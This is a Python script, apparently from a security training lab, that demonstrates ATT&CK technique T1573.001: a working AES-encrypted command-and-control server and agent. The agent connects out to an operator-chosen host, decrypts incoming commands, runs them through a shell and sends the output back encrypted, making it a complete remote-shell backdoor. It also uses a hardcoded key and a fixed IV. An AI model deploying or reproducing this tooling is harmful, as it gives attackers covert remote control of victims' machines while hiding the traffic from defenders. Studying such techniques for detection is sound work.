#!/usr/bin/env python3
"""
T1573.001 – Symmetric Encrypted C2 Channel (AES-256-CBC)
Demonstrates how C2 traffic is encrypted with a shared key.
Server and agent share a pre-placed key (simulates key exchange).
"""
import socket, subprocess, os, sys
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad
import base64, json, threading

KEY = b'HacktifyC2Key123HacktifyC2Key123'  # 32 bytes = AES-256
IV  = b'InitVect12345678'                   # 16 bytes

def encrypt(data: str) -> str:
    cipher = AES.new(KEY, AES.MODE_CBC, IV)
    return base64.b64encode(cipher.encrypt(pad(data.encode(), AES.block_size))).decode()

def decrypt(data: str) -> str:
    cipher = AES.new(KEY, AES.MODE_CBC, IV)
    return unpad(cipher.decrypt(base64.b64decode(data)), AES.block_size).decode()

def run_server(port=7777):
    s = socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(('0.0.0.0', port)); s.listen(5)
    print(f"[*] Encrypted C2 server on port {port}")
    while True:
        conn, addr = s.accept()
        print(f"[+] Agent connected: {addr}")
        while True:
            cmd = input("C2> ").strip()
            if not cmd: continue
            conn.send((encrypt(cmd) + '\n').encode())
            if cmd.lower() == 'exit': break
            data = conn.recv(4096).decode().strip()
            try:  print(f"[output]\n{decrypt(data)}")
            except: print(f"[raw] {data}")
        conn.close()

def run_agent(host='localhost', port=7777):
    s = socket.socket(); s.connect((host, port))
    print(f"[*] Agent connected to {host}:{port}")
    while True:
        data = s.recv(4096).decode().strip()
        if not data: break
        try:
            cmd = decrypt(data)
            print(f"[agent] Executing: {cmd}")
            if cmd.lower() == 'exit': break
            out = subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT, timeout=30).decode(errors='replace')
        except Exception as e: out = str(e)
        s.send((encrypt(out) + '\n').encode())
    s.close()

if __name__ == '__main__':
    mode = sys.argv[1] if len(sys.argv) > 1 else 'server'
    if mode == 'server': run_server()
    else: run_agent(sys.argv[2] if len(sys.argv) > 2 else 'localhost')
